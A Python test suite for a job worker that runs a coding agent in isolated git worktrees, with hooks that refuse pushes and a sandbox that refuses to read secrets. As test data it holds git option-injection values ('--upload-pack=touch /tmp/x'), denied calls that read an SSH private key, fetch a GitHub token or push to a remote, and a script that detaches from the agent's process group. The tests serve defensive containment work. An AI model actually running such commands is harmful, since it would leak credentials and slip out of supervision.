"""The claim loop end to end (SPEC, The worker): a fake service, a fake pull request opener and
a fake `claude` that runs the real generated hook commands, against real git repos with a
local bare repo standing in for GitHub."""

from __future__ import annotations

import json
import os
import time
from pathlib import Path
from unittest import mock
from unittest.mock import patch

from tests.worker import fake_claude
from tests.worker.fakes import FakePullRequestOpener, FakeService, make_job
from tests.worker.helpers import GIT, FakeProof, TempDirTestCase, git, make_origin_and_clone, notes_server, test_config
from worker import bundles
from worker import config as worker_config
from worker import platforms
from worker.claude_runner import HeadlessClaudeRunner
from worker.config import MachineConfig
from worker.git_workspace import Git, WorktreeRecord
from worker.loop import Worker
from worker.outbox import Outbox
from worker.run_folder import RunFolder
from worker.service_client import ServiceError

REPO = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
JOB = "jb_0123456789ab"
BRANCH = "lightkeeper/jb_0123456789ab-1"
TOKEN = "lk_" + "ef" * 32
IDENTITY = {"name": "Your Name", "email": "you@example.com"}


def calls_named(service, name):
    return [index for index, call in enumerate(service.calls) if call[0] == name]


def first_post_with(service, kind):
    """Index in the call log of the first post_events call that carried `kind`."""
    return next(index for index, call in enumerate(service.calls) if call[0] == "post_events" and kind in call[2])


def outside_code_blocks(markdown):
    """The parts of a markdown text that GitHub renders as markdown: not in a fenced block."""
    kept, fence = [], None
    for line in markdown.splitlines():
        stripped = line.lstrip()
        if fence is None and stripped.startswith(("```", "~~~")):
            fence = stripped[:len(stripped) - len(stripped.lstrip(stripped[0]))]
            continue
        if fence is not None:
            if stripped.startswith(fence) and not stripped[len(fence):].strip(fence[0]).strip():
                fence = None
            continue
        kept.append(line)
    return "\n".join(kept)


class LoopTestCase(TempDirTestCase):
    def setUp(self):
        super().setUp()
        self.origin, self.clone, self.seed = make_origin_and_clone(self.root, "octo/demo")
        self.bin = self.root / "bin"
        self.state_dir = self.root / "state"
        self.state_dir.mkdir()
        self.worktrees = self.root / "worktrees"
        self.service = FakeService("buildbox")
        self.prs = FakePullRequestOpener()
        self.scenario(commit=True)
        self.proof = FakeProof()
        self.build()

    def scenario(self, **values):
        values.setdefault("projects_dir", str(self.root / "projects"))
        fake_claude.install_fake_claude(self.bin, values)

    def build(self, folders=None, setup_commands=None, git_identity=IDENTITY, **config_overrides):
        config_overrides.setdefault("claude_bin", str(self.bin / "claude"))
        config_overrides.setdefault("child_path", ["/usr/bin", "/bin"])
        self.config = test_config(self.root, **config_overrides)
        self.machine = MachineConfig("http://127.0.0.1:1", str(self.root / "tokens" / "worker.env"),
                                     str(self.root / "repos"), setup_commands or {}, str(self.worktrees),
                                     git_identity=git_identity, folders=[str(one) for one in folders or [self.clone]])
        # The worker's own environment carries its token; the run's must not.
        worker_environment = dict(os.environ, LIGHTKEEPER_TOKEN=TOKEN)
        runner = HeadlessClaudeRunner(self.config.path("claude_bin"),
                                      worker_config.session_environment(self.config, worker_environment),
                                      self.config["work_tools"], self.config["process_poll_seconds"],
                                      self.config["kill_grace_seconds"],
                                      notes=notes_server(self.config),
                                      proof=self.proof, cache_variables=self.config["cache_variables"],
                                      completion=self.config["completion_prompt"])
        self.worker = Worker(
            config=self.config, machine=self.machine, machine_name="buildbox", state_dir=str(self.state_dir),
            client=self.service, runner=runner, pr_opener=self.prs,
            git=Git(GIT, worker_config.git_environment(), timeout_seconds=60),
            outbox=Outbox(self.state_dir / "outbox.jsonl"), repo_root=REPO,
        )

    def queue_job(self, **fields):
        job = self.service.add_job(make_job(JOB, **fields))
        self.service.offer(job["id"])
        return job

    def origin_branch_sha(self, branch=BRANCH):
        return git(["rev-parse", "--verify", "--quiet", "refs/heads/" + branch], cwd=self.origin, check=False)

    def report(self):
        self.assertTrue(self.service.reports, "the worker made no report")
        return self.service.reports[-1]

    def result_sha(self):
        """The commit of the job's result, which must be nowhere but here."""
        sha = self.service.jobs[JOB]["head_sha"]
        self.assertTrue(sha, self.service.jobs[JOB])
        self.assertEqual(self.origin_branch_sha(), "")
        return sha

    def commit(self, sha, form="%an <%ae>"):
        """What git says of a commit of the job, read in the run's own clone."""
        return git(["log", "-1", "--format=" + form, sha], cwd=str(self.worktrees / ("%s-1" % JOB)))

    def deliver(self, how="pull_request"):
        """The owner accepts, and the worker takes it out. The commit that was delivered."""
        self.service.accept(JOB, how)
        self.assertTrue(self.worker.deliveries.run_one())
        self.assertEqual(self.service.delivery_reports[-1]["outcome"], "delivered", self.service.delivery_reports[-1])
        return self.service.jobs[JOB]["head_sha"]

    def another_round(self, feedback):
        self.service.send_back(JOB, feedback)
        self.service.offer(JOB, resume=True, feedback=feedback)
        self.assertTrue(self.worker.run_once())

    def folder(self, attempt=1):
        return RunFolder.for_job(self.state_dir, JOB, attempt)


class FreshRunTests(LoopTestCase):
    def test_a_fresh_run_ends_with_a_result_that_is_only_here(self):
        self.queue_job()
        self.assertTrue(self.worker.run_once())
        report = self.report()
        self.assertEqual((report["outcome"], report["head_sha"]), ("ready", self.result_sha()))
        self.assertNotIn("pr_url", report)
        self.assertEqual((report["cost_usd"], report["duration_ms"]), (0.12, 3400))
        self.assertEqual((self.service.jobs[JOB]["status"], self.prs.created), ("in_review", []))
        result = self.service.results[(JOB, report["head_sha"])]
        self.assertEqual((result["title"], result["base_branch"], result["attempt"], result["round"]), ("Add a greeting", "main", 1, 0))
        self.assertEqual([file["path"] for file in result["files"]], ["change-first.txt"])
        self.assertIn("+++ b/change-first.txt", result["diff"])

    def test_a_list_of_what_is_left_that_is_too_long_says_that_it_was_cut(self):
        self.build(result_limits=dict(self.config["result_limits"], remaining_max=2))
        self.scenario(commit=True, structured_output=dict(status="done", summary="Done.", follow_ups=["a", "b", "c"]))
        self.queue_job()
        self.worker.run_once()
        result = self.service.results[(JOB, self.report()["head_sha"])]
        self.assertEqual(result["remaining"], ["a", self.config["remaining_cut"].format(count=2)])

    def test_a_repo_that_has_no_origin_goes_from_start_to_a_branch(self):
        git(["remote", "remove", "origin"], cwd=self.clone)
        self.build()
        self.queue_job(repo="local.buildbox/octo__demo")
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "ready", self.report())
        self.assertEqual(self.service.deliveries, {"local.buildbox/octo__demo": ["branch"]})
        before = git(["rev-parse", "HEAD"], cwd=self.clone)
        head = self.deliver("branch")
        self.assertEqual(git(["rev-parse", "refs/heads/" + BRANCH], cwd=self.clone), head)
        self.assertEqual((git(["rev-parse", "HEAD"], cwd=self.clone), git(["status", "--porcelain"], cwd=self.clone)), (before, ""))

    def test_the_run_is_started_with_its_session_and_branch_before_claude_runs(self):
        self.queue_job()
        self.worker.run_once()
        start = next(call for call in self.service.calls if call[0] == "start")
        self.assertEqual(start[3], BRANCH)
        argv = fake_claude.calls(self.bin)[0]["argv"]
        self.assertEqual(argv[argv.index("--session-id") + 1], start[2])

    def test_the_work_order_tells_the_agent_where_to_work_and_not_to_push(self):
        self.queue_job()
        self.worker.run_once()
        call = fake_claude.calls(self.bin)[0]
        worktree = str(self.worktrees / ("%s-1" % JOB))
        self.assertEqual(call["cwd"], worktree)
        self.assertIn(worktree, call["stdin"])
        self.assertIn("Do not push", call["stdin"])
        self.assertIn("Add a GREETING file that says hello.", call["stdin"])

    def test_the_run_environment_holds_no_token(self):
        self.queue_job()
        self.worker.run_once()
        environment = fake_claude.calls(self.bin)[0]["env"]
        self.assertNotIn("LIGHTKEEPER_TOKEN", environment)
        self.assertNotIn(TOKEN, json.dumps(environment))
        self.assertEqual(environment["GIT_TERMINAL_PROMPT"], "0")

    def test_the_pull_request_is_opened_against_the_base_from_the_job_branch(self):
        self.scenario(commit=True, structured_output={"summary": "Made the change."})
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(self.deliver(), self.origin_branch_sha())
        created = self.prs.created[0]
        self.assertEqual((created["repo"], created["base"], created["head"]), ("octo/demo", "main", BRANCH))
        self.assertEqual(created["title"], "Add a greeting")
        self.assertIn(JOB, created["body"])
        self.assertIn("Made the change.", created["body"])

    def test_every_step_is_traced_and_the_outbox_is_empty_afterwards(self):
        self.queue_job()
        self.worker.run_once()
        kinds = self.service.kinds()
        for kind in ["worker.worktree_created", "session.SessionStart", "session.Stop", "session.SessionEnd",
                     "worker.result_made", "worker.transcript_uploaded"]:
            self.assertIn(kind, kinds)
        self.assertFalse({"worker.pushed", "worker.pr_created"} & set(kinds))
        self.assertEqual(self.service.events_of("worker.result_made")[0]["detail"]["head_sha"], self.result_sha())
        self.deliver()
        pushed = self.service.events_of("worker.pushed")[0]
        self.assertEqual(pushed["detail"]["head_sha"], self.origin_branch_sha())
        self.assertEqual(self.service.events_of("worker.pr_created")[0]["detail"]["pr_url"],
                         "https://github.com/octo/demo/pull/7")
        # The clone is the machine's, not the job's.
        self.assertEqual({event["kind"] for event in self.service.events if event["job_id"] != JOB}, {"worker.clone_made"})
        self.assertEqual(Outbox(self.state_dir / "outbox.jsonl").pending(), [])

    def test_the_transcript_is_uploaded_before_the_report(self):
        self.queue_job()
        self.worker.run_once()
        names = [call[0] for call in self.service.calls]
        self.assertLess(names.index("put_transcript"), names.index("report"))
        stored = self.service.transcripts[0]
        self.assertEqual(stored["round"], 0)
        self.assertIn(b"Add a GREETING", stored["data"])

    def test_the_settings_file_denies_the_state_dir_and_runs_the_hook(self):
        self.queue_job()
        self.worker.run_once()
        settings = json.loads(self.folder().settings_path.read_text())
        self.assertIn(str(self.state_dir), settings["sandbox"]["filesystem"]["denyRead"])
        self.assertIn("hook_entry.py", settings["hooks"]["PreToolUse"][0]["hooks"][0]["command"])

    def test_heartbeat_lists_the_repos_that_are_in_the_code_folders(self):
        self.build(folders=[self.root / "clones", self.root / "missing"])
        self.worker.run_once()
        heartbeat = next(call for call in self.service.calls if call[0] == "heartbeat")
        self.assertEqual(heartbeat[1], ["octo/demo"])

    def test_nothing_to_claim_does_no_work(self):
        self.assertFalse(self.worker.run_once())
        self.assertEqual(fake_claude.calls(self.bin), [])

    def test_an_unreachable_service_does_no_work(self):
        self.service.unreachable = True
        self.assertFalse(self.worker.run_once())

    def test_a_setup_command_runs_in_the_worktree_and_is_traced(self):
        self.build(setup_commands={"octo/demo": "echo ready > .setup-done"})
        self.queue_job()
        self.worker.run_once()
        setup = self.service.events_of("worker.setup_ran")[0]
        self.assertEqual(setup["detail"]["exit_code"], 0)
        self.assertEqual(self.report()["outcome"], "ready")


class ForkTests(LoopTestCase):
    """A job with a head_repo pushes its branch to that fork and opens the pull request
    from it; the job's own repo gets nothing pushed."""

    FORK = "forker/demo"

    def setUp(self):
        super().setUp()
        self.fork = self.root / "fork.git"
        git(["init", "--bare", "-b", "main", str(self.fork)])
        git(["config", "url.%s.insteadOf" % self.fork, "https://github.com/%s.git" % self.FORK], cwd=self.clone)

    def fork_branch_sha(self):
        return git(["rev-parse", "--verify", "--quiet", "refs/heads/" + BRANCH], cwd=self.fork, check=False)

    def test_the_branch_goes_to_the_fork_and_the_pull_request_comes_from_it(self):
        self.queue_job(head_repo=self.FORK)
        self.worker.run_once()
        self.assertEqual((self.report()["outcome"], self.fork_branch_sha()), ("ready", ""))
        self.assertEqual(self.deliver(), self.fork_branch_sha())
        self.assertEqual(self.origin_branch_sha(), "")
        created = self.prs.created[0]
        self.assertEqual((created["repo"], created["head"], created["head_owner"]), ("octo/demo", BRANCH, "forker"))
        self.assertEqual(self.service.events_of("worker.pushed")[0]["detail"]["remote"], self.FORK)

    def test_a_feedback_round_pushes_to_the_fork_again(self):
        self.queue_job(head_repo=self.FORK)
        self.worker.run_once()
        first = self.deliver()
        self.another_round("Please also say goodbye.")
        self.assertEqual(self.fork_branch_sha(), first)
        self.assertEqual(self.deliver(), self.fork_branch_sha())
        self.assertNotEqual(self.fork_branch_sha(), first)
        self.assertEqual(self.origin_branch_sha(), "")

    def test_a_head_repo_that_is_not_a_fork_slug_is_never_run(self):
        for head_repo in ["octo/demo", "OCTO/demo", "--upload-pack=x", "forker"]:
            with self.subTest(head_repo=head_repo):
                self.service.reports.clear()
                self.queue_job(head_repo=head_repo)
                self.worker.run_once()
                self.assertEqual(self.report()["outcome"], "failed")
                self.assertIn("cannot run on this machine", self.report()["note"])
        self.assertEqual(fake_claude.calls(self.bin), [])


class FeedbackRoundTests(LoopTestCase):
    def test_a_feedback_round_resumes_the_same_session_and_updates_the_pull_request_once_accepted(self):
        self.queue_job()
        self.worker.run_once()
        first_head = self.deliver()
        session_id = self.service.jobs[JOB]["session_id"]
        self.another_round("Please also say goodbye.")
        second = fake_claude.calls(self.bin)[-1]
        self.assertEqual(second["argv"][second["argv"].index("--resume") + 1], session_id)
        self.assertIn("Please also say goodbye.", second["stdin"])
        self.assertEqual(second["cwd"], str(self.worktrees / ("%s-1" % JOB)))
        self.assertEqual((self.report()["outcome"], self.origin_branch_sha(), self.prs.comments), ("ready", first_head, []))
        self.assertEqual(self.deliver(), self.origin_branch_sha())
        self.assertNotEqual(self.origin_branch_sha(), first_head)
        self.assertEqual((len(self.prs.created), len(self.prs.comments)), (1, 1))
        self.assertIn("Please also say goodbye.", self.prs.comments[0]["body"])
        self.assertEqual([t["round"] for t in self.service.transcripts], [0, 1])
        self.assertIn("worker.pr_commented", self.service.kinds())

    def test_a_feedback_round_before_anything_was_accepted_gives_one_commit_on_the_base(self):
        self.queue_job()
        self.worker.run_once()
        first = self.result_sha()
        self.another_round("Please also say goodbye.")
        second = self.result_sha()
        self.assertNotEqual(second, first)
        # Nobody has the first result, so it is not in the history of the second.
        self.assertEqual(self.commit(second, "%P"), git(["rev-parse", "HEAD"], cwd=self.clone))
        self.assertIn("round 1", self.commit(second, "%B"))

    def test_a_round_begins_with_the_last_result_and_not_with_what_a_failed_one_left(self):
        self.queue_job()
        self.worker.run_once()
        self.scenario(commit=True, stop="failure", exit_code=1, shell=["echo junk > junk.txt; echo junk >> change-first.txt"])
        self.another_round("Again.")
        self.assertEqual(self.report()["outcome"], "failed")
        self.scenario(commit=False, shell=["echo fine > fine.txt"])
        self.another_round("And again.")
        self.assertEqual(self.report()["outcome"], "ready", self.report())
        result = self.service.results[(JOB, self.result_sha())]
        self.assertEqual(sorted(file["path"] for file in result["files"]), ["change-first.txt", "fine.txt"])
        self.assertNotIn("junk", result["diff"])

    def test_a_feedback_round_with_no_new_commit_fails_and_leaves_the_job_in_review(self):
        self.queue_job()
        self.worker.run_once()
        self.scenario(commit=False)
        self.service.send_back(JOB, "Nothing really.")
        self.service.offer(JOB, resume=True, feedback="Nothing really.")
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertEqual(self.service.jobs[JOB]["status"], "in_review")
        self.assertEqual(self.prs.comments, [])

    def test_a_feedback_round_whose_worktree_is_gone_reports_failed(self):
        self.queue_job()
        self.worker.run_once()
        meta = self.folder().read_meta()
        self.worker.git.remove_worktree(WorktreeRecord.from_dict(meta["worktree_record"]), str(self.worktrees))
        self.service.send_back(JOB, "More.")
        self.service.offer(JOB, resume=True, feedback="More.")
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertIn("missing", self.report()["note"])

    def test_a_feedback_round_whose_session_transcript_is_gone_fails_with_a_named_note(self):
        # Claude Code cleans up old transcripts; --resume would then fail with no explanation.
        self.queue_job()
        self.worker.run_once()
        session_id = self.service.jobs[JOB]["session_id"]
        os.remove(str(self.root / "projects" / "-fake-project" / (session_id + ".jsonl")))
        self.service.send_back(JOB, "More.")
        self.service.offer(JOB, resume=True, feedback="More.")
        self.worker.run_once()
        self.assertEqual(len(fake_claude.calls(self.bin)), 1)
        report = self.report()
        self.assertEqual(report["outcome"], "failed")
        self.assertIn("transcript", report["note"])
        self.assertIn("requeue", report["note"])


class FailedRoundTests(LoopTestCase):
    def test_a_failed_turn_reports_failed_and_still_uploads_the_transcript(self):
        self.scenario(commit=True, stop="failure", exit_code=1)
        self.queue_job()
        self.worker.run_once()
        report = self.report()
        self.assertEqual(report["outcome"], "failed")
        self.assertTrue(report["note"])
        self.assertNotIn("head_sha", report)
        self.assertEqual(len(self.service.transcripts), 1)
        self.assertEqual(self.prs.created, [])
        self.assertEqual(self.origin_branch_sha(), "")

    def test_a_turn_that_paused_with_background_work_is_a_failed_round(self):
        self.scenario(commit=True, stop="paused")
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertIn("paused", self.report()["note"])

    def test_no_new_commit_is_a_failed_round_and_nothing_is_pushed(self):
        self.scenario(commit=False)
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertIn("no new commit", self.report()["note"])
        self.assertEqual(self.origin_branch_sha(), "")

    def test_a_run_that_says_nothing_was_left_to_change_is_reported_with_what_it_found(self):
        self.scenario(commit=False, structured_output={"status": "done",
                                                       "summary": "Fixed in 1a2b3c; test_dates covers {it}."})
        self.queue_job()
        self.worker.run_once()
        report = self.report()
        self.assertEqual((report["outcome"], report["run"]["failure_mode"]), ("failed", "no_new_commit"))
        self.assertIn("says nothing was left to change: Fixed in 1a2b3c; test_dates covers {it}.", report["note"])
        for answer in (None, {"status": "partial", "summary": "Half."}, {"status": "done", "summary": " "}):
            with self.subTest(answer=answer):
                self.assertEqual(self.worker.no_commit_note(answer), "the run made no new commit")

    def test_the_work_orders_say_what_to_do_about_a_fixed_fault_and_a_ci_file(self):
        for name in ("work_order_template", "feedback_template"):
            with self.subTest(name=name):
                text = self.worker.config[name]
                self.assertIn("If the fault is already fixed, change no product code.", text)
                self.assertIn("Never try to create or edit a CI file", text)

    def test_changes_left_uncommitted_are_in_the_result(self):
        self.scenario(commit=False, leave_uncommitted=True)
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "ready")
        self.assertEqual(len(self.service.events_of("worker.committed_leftovers")), 1)
        self.assertTrue(self.service.results[(JOB, self.result_sha())]["files"])

    def test_leftover_commits_carry_the_users_identity_not_an_invented_one(self):
        # The owner's rule: git work carries their identity only (the worker's own commits too).
        self.scenario(commit=False, leave_uncommitted=True)
        self.queue_job()
        self.worker.run_once()
        shown = self.commit(self.result_sha(), "%an <%ae>|%cn <%ce>")
        self.assertEqual(shown, "Your Name <you@example.com>|Your Name <you@example.com>")

    def test_leftover_commits_fall_back_to_the_global_git_identity(self):
        home = self.root / "home"
        home.mkdir()
        (home / ".gitconfig").write_text("[user]\n\tname = Global Person\n\temail = global@example.com\n")
        self.build(git_identity=None)
        self.worker.git = Git(GIT, worker_config.git_environment(dict(os.environ, HOME=str(home))), 60)
        self.scenario(commit=False, leave_uncommitted=True)
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(self.commit(self.result_sha()), "Global Person <global@example.com>")

    def test_with_no_identity_anywhere_nothing_is_started_instead_of_inventing_one(self):
        home = self.root / "empty-home"
        home.mkdir()
        self.build(git_identity=None)
        self.worker.git = Git(GIT, worker_config.git_environment(dict(os.environ, HOME=str(home),
                                                                       XDG_CONFIG_HOME=str(home))), 60)
        self.scenario(commit=False, leave_uncommitted=True)
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertIn("name and email", self.report()["note"])
        self.assertEqual(self.origin_branch_sha(), "")
        self.assertEqual(fake_claude.calls(self.bin), [], "a model was paid before anybody looked")

    def test_a_session_sees_no_global_git_config_and_the_result_is_by_the_person_in_the_works_own_words(self):
        self.scenario(commit=False, shell=["echo x > a.txt; git add a.txt; git commit -qm 'By the agent'"])
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(fake_claude.calls(self.bin)[0]["env"]["GIT_CONFIG_GLOBAL"], "/dev/null")
        self.assertEqual(self.report()["outcome"], "ready", self.report())
        self.assertEqual(self.commit(self.result_sha(), "%an <%ae>|%s"), "Your Name <you@example.com>|Add a greeting")

    def test_a_setup_command_keeps_the_global_git_config(self):
        self.build(setup_commands={"octo/demo": "printf '%s' \"${GIT_CONFIG_GLOBAL-open}\" > \"$HOME/seen\""})
        with mock.patch.dict(os.environ, {"HOME": str(self.root)}):
            self.queue_job()
            self.worker.run_once()
        self.assertEqual((self.root / "seen").read_text(), "open")

    def test_a_task_is_checked_only_after_everything_else_had_nothing(self):
        asked = []
        self.service.next_task_check = lambda: asked.append(1) or {"check": None}
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(asked, [])  # there was a job
        self.worker.run_once()
        self.assertEqual(asked, [1])

    def test_a_blocked_machine_asks_for_no_task_to_check(self):
        asked = []
        self.service.next_task_check = lambda: asked.append(1) or {"check": None}
        self.proof.reason = "it did not hold"
        self.assertFalse(self.worker.run_once())
        self.assertEqual(asked, [])

    def test_a_service_without_task_checks_is_no_trouble(self):
        def old():
            raise ServiceError(404, "not_found", "no such route")
        self.service.next_task_check = old
        with mock.patch("worker.loop.log.warning") as warning:
            self.assertFalse(self.worker.check_a_task())
        warning.assert_not_called()

    def test_a_machine_that_has_not_proved_itself_starts_no_session_and_says_why(self):
        self.proof.problem = lambda: "it did not hold"  # it changed since the job was claimed
        self.queue_job()
        self.worker.run_once()
        report = self.report()
        self.assertEqual((report["outcome"], report["run"]["failure_mode"]), ("failed", "isolation_not_proven"))
        self.assertIn("it did not hold", report["note"])
        self.assertEqual(fake_claude.calls(self.bin), [])

    def test_a_turn_that_may_have_left_something_running_is_not_pushed(self):
        with mock.patch.object(platforms, "processes_inside", side_effect=platforms.ProcessToolError("no list")):
            self.queue_job()
            self.worker.run_once()
        self.assertEqual(self.report()["run"]["failure_mode"], "sweep_failed")
        self.assertEqual(self.origin_branch_sha(), "")

    def test_a_rewritten_git_pointer_fails_the_round_before_anything_is_committed_or_pushed(self):
        self.scenario(commit=True, leave_uncommitted=True, tamper_pointer=True)
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertIn(".git pointer", self.report()["note"])
        self.assertEqual(self.origin_branch_sha(), "")
        self.assertNotIn("worker.committed_leftovers", self.service.kinds())

    def test_a_job_for_a_repo_this_machine_does_not_hold_is_started_and_reported_failed(self):
        self.queue_job(repo="octo/elsewhere")
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertIn("cannot run on this machine", self.report()["note"])
        self.assertEqual(fake_claude.calls(self.bin), [])

    def test_a_job_whose_branch_is_not_its_own_is_never_run(self):
        self.queue_job(branch="main")
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertEqual(fake_claude.calls(self.bin), [])

    def test_a_base_branch_that_could_be_an_option_is_never_run(self):
        self.queue_job(base_branch="--upload-pack=touch /tmp/x")
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertEqual(fake_claude.calls(self.bin), [])


class DenialTests(LoopTestCase):
    def test_permission_denials_in_the_result_become_tool_denied_events(self):
        self.scenario(commit=True, permission_denials=[
            {"tool_name": "Read", "tool_use_id": "toolu_9", "tool_input": {"file_path": "/Users/x/.ssh/id_rsa"}}])
        self.queue_job()
        self.worker.run_once()
        denied = self.service.events_of("tool.denied")
        self.assertEqual(len(denied), 1)
        self.assertEqual(denied[0]["detail"]["source"], "permission_rule")
        self.assertEqual(denied[0]["detail"]["input"], "/Users/x/.ssh/id_rsa")

    def test_the_same_attempt_claimed_again_within_a_second_keeps_both_old_folders(self):
        self.scenario(commit=True)
        with patch("time.time", lambda: 1_800_000_000.0):
            for _ in range(3):
                self.queue_job()
                self.worker.run_once()
                self.assertEqual(self.report()["outcome"], "ready", self.report())
        runs = os.path.join(self.worker.state_dir, "runs")
        self.assertEqual(len([name for name in os.listdir(runs) if "-superseded-" in name]), 2)

    def test_half_a_character_in_a_refused_command_or_an_answer_costs_neither_the_result_nor_the_trace(self):
        push = {"tool_name": "Bash", "tool_input": {"command": "git push evil HEAD #\ud800"}}
        for case in ({"tool_calls": [push]}, {"permission_denials": [dict(push, tool_use_id="toolu_9")]},
                     {"structured_output": {"status": "done", "summary": "cut \ud800"}}):
            with self.subTest(list(case)[0]):
                self.scenario(commit=True, **case)
                self.queue_job()
                self.worker.run_once()
                self.assertEqual(self.report()["outcome"], "ready", self.report())
                self.assertEqual(self.worker.outbox.pending(), [])
        self.assertEqual([event["detail"]["input"][:18] for event in self.service.events_of("tool.denied")],
                         ["git push evil HEAD"] * 2)

    def test_a_tool_call_the_hook_denies_is_refused_and_traced(self):
        self.scenario(commit=True, tool_calls=[{"tool_name": "Bash", "tool_input": {"command": "git push origin HEAD"}}])
        self.queue_job()
        self.worker.run_once()
        hook_exits = fake_claude.calls(self.bin)[0]["hook_exits"]
        self.assertIn({"event": "PreToolUse", "codes": [2]}, hook_exits)
        denied = self.service.events_of("tool.denied")
        self.assertEqual(denied[0]["detail"]["source"], "hook")
        self.assertEqual(denied[0]["detail"]["input"], "git push origin HEAD")

    def test_a_call_the_hook_refused_is_recorded_once_even_though_the_result_lists_it_too(self):
        self.scenario(commit=True, hook_denials_in_result=True, tool_calls=[
            {"tool_name": "Bash", "tool_input": {"command": "gh auth token"}},
            {"tool_name": "Bash", "tool_input": {"command": "git push origin HEAD"}}],
            permission_denials=[{"tool_name": "Read", "tool_use_id": "toolu_rule",
                                 "tool_input": {"file_path": "/Users/x/.ssh/id_rsa"}}])
        self.queue_job()
        self.worker.run_once()
        denied = self.service.events_of("tool.denied")
        by_id = {}
        for event in denied:
            by_id.setdefault(event["detail"]["tool_use_id"], []).append(event["detail"]["source"])
        # The hook's record wins: it carries the reason.
        self.assertEqual(by_id, {"toolu_fake_0": ["hook"], "toolu_fake_1": ["hook"],
                                 "toolu_rule": ["permission_rule"]})


class KillTests(LoopTestCase):
    def test_a_turn_past_its_timeout_is_killed_and_reported_failed(self):
        self.scenario(commit=True, sleep_seconds=30)
        self.build(turn_timeout_seconds=1)
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertIn("timeout", self.service.events_of("worker.run_killed")[0]["detail"]["reason"])
        self.assertIn("killed", self.report()["note"])

    def test_a_409_on_renew_kills_the_run_removes_the_worktree_and_reports_nothing(self):
        self.scenario(commit=True, sleep_seconds=30)
        self.service.renew_error = ServiceError(409, "not_owner", "cancelled")
        self.service.renew_error_only_while_running = True
        self.queue_job()
        started = time.time()
        self.worker.run_once()
        self.assertLess(time.time() - started, 20)
        # The turn was running and the runner killed it.
        self.assertEqual(self.folder().turn_path(0, "exit").read_text().strip(), "killed")
        self.assertEqual(self.service.reports, [])
        killed = self.service.events_of("worker.run_killed")[0]
        self.assertEqual((killed["detail"]["status"], killed["detail"]["turn_ran"]), (409, True))
        self.assertIn("worker.cleaned_up", self.service.kinds())
        self.assertFalse(os.path.exists(str(self.worktrees / ("%s-1" % JOB))))
        self.assertEqual(self.origin_branch_sha(), "")

    def test_a_run_cancelled_mid_turn_still_uploads_its_transcript(self):
        # A run an approver cancelled is often the one worth reading.
        self.scenario(commit=True, sleep_seconds=30)
        self.build(lease_renew_seconds=0.2)
        renew = self.service.renew

        def cancelled_once_it_has_written(job_id):
            # Not after a fixed wait: on a busy machine the turn may have written nothing by then.
            if list((self.root / "projects").glob("*/*.jsonl")):
                raise ServiceError(409, "not_owner", "cancelled")
            return renew(job_id)
        self.service.renew = cancelled_once_it_has_written
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(len(self.service.transcripts), 1)
        self.assertEqual(self.service.transcripts[0]["round"], 0)
        names = [call[0] for call in self.service.calls]
        self.assertNotIn("report", names)
        self.assertIn("worker.transcript_uploaded", self.service.kinds())

    def test_a_cancel_that_lands_while_the_result_is_made_hands_nothing_in(self):
        from worker import results
        service, real = self.service, results.prepare_hand_in

        def make_then_cancel(*given):
            real(*given)
            service.renew_error = ServiceError(409, "not_owner", "cancelled")
            time.sleep(1)  # several renewal ticks
        self.queue_job()
        with mock.patch.object(results, "prepare_hand_in", make_then_cancel):
            self.worker.run_once()
        self.assertEqual((self.service.reports, self.service.results), ([], {}))
        self.assertTrue(self.service.events_of("worker.run_killed"))

    def test_stopping_a_later_round_keeps_the_result_before_it(self):
        self.queue_job()
        self.worker.run_once()
        head = self.result_sha()
        self.scenario(commit=True, shell=["echo half > half.txt; sleep 30"])
        renew = self.service.renew

        def stopped_once_it_works(job_id):
            if (self.worktrees / ("%s-1" % JOB) / "half.txt").exists():
                self.service.jobs[JOB].update(status="in_review", round=2)
                raise ServiceError(409, "wrong_state", "stopped")
            return renew(job_id)
        self.service.renew = stopped_once_it_works
        self.build(lease_renew_seconds=0.2)
        self.another_round("More.")
        self.assertEqual(len(self.service.reports), 1)
        self.worker.clean_up_finished_runs()
        worktree = self.worktrees / ("%s-1" % JOB)
        self.assertEqual((git(["rev-parse", "HEAD"], cwd=worktree), (worktree / "half.txt").exists()), (head, False))
        self.service.renew = renew
        self.assertEqual(self.deliver(), head)
        self.assertEqual(self.origin_branch_sha(), head)

    def install_escaper(self):
        script = self.root / "escape.py"
        script.write_text(
            "import os, time\n"
            "os.setsid()\n"
            "for _ in range(400):\n"
            "    with open('grow.txt', 'a') as handle:\n"
            "        handle.write('x')\n"
            "    time.sleep(0.05)\n")
        return "/usr/bin/python3 %s </dev/null >/dev/null 2>&1 &" % script

    def test_a_process_that_escaped_the_turn_is_killed_and_traced(self):
        self.scenario(commit=True, shell=[self.install_escaper(), "sleep 0.5"])
        self.queue_job()
        self.worker.run_once()
        escaped = [event for event in self.service.events_of("worker.run_killed")
                   if "left the turn's process group" in event["detail"]["reason"]]
        self.assertEqual(len(escaped), 1)
        self.assertIsInstance(escaped[0]["detail"]["pid"], int)


class HeartbeatDuringJobTests(LoopTestCase):
    def test_heartbeats_continue_while_a_long_turn_runs(self):
        # Otherwise a busy machine shows as off and loses "best placed" (SPEC, Machines).
        self.scenario(commit=True, sleep_seconds=1.5)
        self.queue_job()
        self.worker.run_once()
        heartbeats = [call for call in self.service.calls if call[0] == "heartbeat"]
